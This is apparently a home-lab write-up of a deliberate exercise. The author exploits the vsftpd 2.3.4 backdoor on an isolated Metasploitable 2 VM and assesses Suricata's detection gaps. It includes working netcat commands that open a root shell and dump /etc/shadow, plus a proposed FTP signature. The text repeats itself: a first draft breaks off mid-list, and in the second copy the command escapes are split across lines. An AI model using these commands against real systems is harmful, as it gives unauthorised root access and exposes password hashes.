# INV-04: vsftpd 2.3.4 backdoor on Metasploitable 2 (exercise)

## Detected
2026-12-11. Monitoring did not find this and I trigerred it on purpose. Metasploitable 2 (VM 104, 192.168.30.50) ships with an intentially planted vulnerability, which I triggered on purpose to see what my setup catches and what it misses.

## Summary
The vsftpd 2.3.4 on Metasploitable 2 contains a backdoor (CVE-2011-2523). Sending an FTP username ending in `:)` causes the server to open up a root shell on TCP port 6200, with no password needed. I triggered it from my laptop (Admin network), which the router already allows into the Lab VLAN. I gained full root access and dumped /etc/shadow. Suricata's built-in rules only caught one symptom of this: a command response containing `uid=0(root)`. It missed the FTP trigger itself, and the password file leaving the network.

## Timeline
- 2026-12-11, morning: I imported Metasploitable 2, isolated it (TC-06) and took a snapshot called `clean`.
- Afternoon: I ran `nmap -sV -sC -p-` against it (`00-audit/evidence/metasploitable/nmap-full-2026-12-11.txt`). Port 21 showed`vsftpd 2.3.4` and `ftp-anon` also open.
- I tried the Metasploit module `exploit/unix/ftp/vsftpd_234_backdoor` several times, it spawned the backdoor but never reliably gave me a working session. The module's own internal check (which also sends out `id`) consumed the backdoor's single-use connection each and every time, which is why nothing came back on a manual connection attempt sraight afterwards.
- 21:00: a packet capture on the mirror port (`tcpdump` on the Suricata VM) showed the module's internal `id` command and the the VM's reply `uid=0(root) gid=0(root)`. It then showed the module trying and failing to fetch and run a payload from my laptop.
- 21:13:This time, I triggered the backdoor directly over raw FTP instead of through Metasploit, and read the output myself:

      (printf 'USER x:)\r\n'; printf 'PASS x\r\n'; sleep 1) | nc -q1 192.168.30.50 21
      (printf 'id\n'; printf 'whoami\n'; printf 'cat /etc/shadow\n'; sleep 2) | nc -q2 192.168.30.50 6200

  This gave me root access and the full contents of `/etc/shadow`.
- After:I rolled the VM back to the `clean` snapshot.

## Evidence
FTP side, when the trigger fires:

    220 (vsFTPd 2.3.4)
    331 Please specify the password.
    500 OOPS: priv_sock_get_result

(`500 OOPS: priv_sock_get_result` is the backdoor firing; it is not a normal FTP response.)

Shell side, over the one-shot root shell on port 6200:

    uid=0(root) gid=0(root)
    root
    root:$1$...:14747:0:99999:7:::
    (the rest of /etc/shadow, all accounts, one password hash per line for every account)

Suricata, `fast.log`, alerts with 192.168.30.50:6200 as the source:

    12/11/2026-20:53:43.095357  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:38135
    12/11/2026-21:00:42.018614  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:36161
    12/11/2026-21:13:11.915180  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:59258

All three alerts are the same signature, each matches when `id` ran: Metasploit module's check, my manual `nc` test, and the final full extraction. The /etc/shadow dump in the final session didn't trigger an alert of it's own.

## Source and destination
- Source (attacker): my laptop, 192.168.88.244, Admin network.
- Target: Metasploitable 2, 192.168.30.50, Lab VLAN (VLAN 20).
- Allowed by design: the router rule `seg: admin to lab` lets Admin reach the Lab VLAN, which is what made this test possible from my laptop rather than needing a second VM being setup inside the Lab.

## Classification
Deliberate exploitation of a known, planted vulnerability. This was not an unexpected intrusion; this VM exists exactly for this purpose.

## Impact (in a real scenario)
- Full root access to the host, with no credentials needed.
- Every password hash on the system readable with one command.
- An attacker has everything needed to pivot, persist, or crack the hashes they captured offline

## Response
- Isolated in VM in advance (TC-06): it cannot start a connection to anything outside its own /24, so an attacker using this box as a foothold couldn't reach the internet or the rest of the network.
- Logged the fixed DHCP lease and the router drop rule before first boot, so the VM had a known and controlled identity throughout.
- Rolled the VM back to its `clean` snapshot after testing.

## Tuning or prevention
This is the main finding: **Suricata's response to a successful, well-known, named exploit (CVE-2011-2523) rasied one single generic alert that matches "a shell command returned root," not anything specific to this vulnerability.**
- The built-in rule (`sid:2100498`) matched command output, not the vulnerability. # INV-04: vsftpd 2.3.4 backdoor on Metasploitable 2 (exercise)

## Detected
2026-12-11. Monitoring didn't find this. I triggered it on purpose. Metasploitable 2 (VM 104, 192.168.30.50) ships with a planted vulnerability, and I wanted to see what my setup would catch and what it would miss.

## Summary
The vsftpd 2.3.4 on Metasploitable 2 has a backdoor (CVE-2011-2523). If you send an FTP username ending in `:)`, the server opens a root shell on TCP port 6200 with no password. I triggered it from my laptop on the Admin network, which the router already lets into the Lab VLAN. I got full root access and dumped `/etc/shadow`.

Suricata's built-in rules caught only one side effect: a generic alert for a command response containing `uid=0(root)`. It missed the FTP trigger, and it missed the password file leaving the network.

## Timeline
- 2026-12-11, morning: I imported Metasploitable 2, isolated it (TC-06) and took a snapshot called `clean`.
- Afternoon: I ran `nmap -sV -sC -p-` against it (`00-audit/evidence/metasploitable/nmap-full-2026-12-11.txt`). Port 21 showed `vsftpd 2.3.4`, and anonymous FTP was open too.
- I tried the Metasploit module `exploit/unix/ftp/vsftpd_234_backdoor` several times. It opened the backdoor but never reliably gave me a working session. Its own check runs `id`, which uses up the backdoor's single-use connection. That's why a manual connection straight afterwards got nothing.
- 21:00: A packet capture on the mirror port (`tcpdump` on the Suricata VM) showed the module's `id` command and the reply `uid=0(root) gid=0(root)`. Then it showed the module trying, and apparently failing, to fetch and run a payload from my laptop.
- 21:13: I skipped Metasploit and triggered the backdoor over raw FTP, then read the output myself:

      (printf 'USER x:)
'; printf 'PASS x
'; sleep 1) | nc -q1 192.168.30.50 21
      (printf 'id
'; printf 'whoami
'; printf 'cat /etc/shadow
'; sleep 2) | nc -q2 192.168.30.50 6200

  That gave me root and the full contents of `/etc/shadow`.
- Afterwards: I rolled the VM back to the `clean` snapshot.

## Evidence
FTP side, when the trigger fires:

    220 (vsFTPd 2.3.4)
    331 Please specify the password.
    500 OOPS: priv_sock_get_result

The `500 OOPS: priv_sock_get_result` line is the backdoor firing. A normal FTP server doesn't send it.

Shell side, over the one-shot root shell on port 6200:

    uid=0(root) gid=0(root)
    root
    root:$1$...:14747:0:99999:7:::
    (the rest of /etc/shadow, one password hash per line for every account)

Suricata `fast.log`, alerts with 192.168.30.50:6200 as the source:

    12/11/2026-20:53:43.095357  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:38135
    12/11/2026-21:00:42.018614  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:36161
    12/11/2026-21:13:11.915180  [1:2100498:7] GPL ATTACK_RESPONSE id check returned root {TCP} 192.168.30.50:6200 -> 192.168.88.244:59258

All three alerts are the same signature. Each matches a moment when `id` ran: the Metasploit module's check, my manual `nc` test, and the final extraction. The `/etc/shadow` dump in that last session didn't trigger any alert of its own.

## Source and destination
- Attacker: my laptop, 192.168.88.244, Admin network.
- Target: Metasploitable 2, 192.168.30.50, Lab VLAN (VLAN 20).
- The router rule `seg: admin to lab` allows this. That's why I could test from my laptop without setting up a second VM inside the Lab.

## Classification
Deliberate exploitation of a known, planted vulnerability. This was not an unexpected intrusion. The VM exists for exactly this.

## Impact (in a real scenario)
- Full root access with no credentials.
- Every password hash on the system readable with one command.
- An attacker could then pivot, set up persistence, or crack the hashes offline.

## Response
- Isolated the VM beforehand (TC-06). It can't start connections to anything outside its own /24, so an attacker using it as a foothold couldn't reach the internet or the rest of the network.
- Logged the fixed DHCP lease and the router drop rule before first boot, so the VM had a known, controlled identity throughout.
- Rolled it back to `clean` after testing.

## Tuning and prevention
The main finding: **for a successful, well-known exploit (CVE-2011-2523), Suricata raised one generic alert meaning "a shell command returned root". Nothing in it was specific to this vulnerability.**
- Rule `sid:2100498` matches command output, not the vulnerability. It would fire for any remote shell that returns `id`. In principle it could also fire on harmless traffic containing that exact string.
- Nothing flagged the FTP trigger `USER x:)`, even though it's a fixed string unique to this exploit and easy to write a signature for.
- Nothing flagged `/etc/shadow` leaving the network, even in the same session as the alert that did fire. A rule matching `root:$1$` or similar in outbound traffic would have caught it.
- A custom rule would be simple: alert on `USER` followed by `:)` in an FTP control stream on port 21, for example `content:"USER"; content:":)"; distance:0;`. That catches the actual attack instead of a side effect three steps later.
- Practical lesson: the Metasploit module's own verification step uses up the single-use backdoor connection, so you can't run the module and then grab the shell yourself. Triggering it over raw FTP instead, without the module, worked every time.
- Still untested: whether Suricata sees any of this if it comes from `lab-test` instead of the Admin network. Traffic that stays inside VLAN 20 never reaches the router or the mirrored interface, so Suricata may not see it at all. That's the planned same-VLAN blind-spot test.
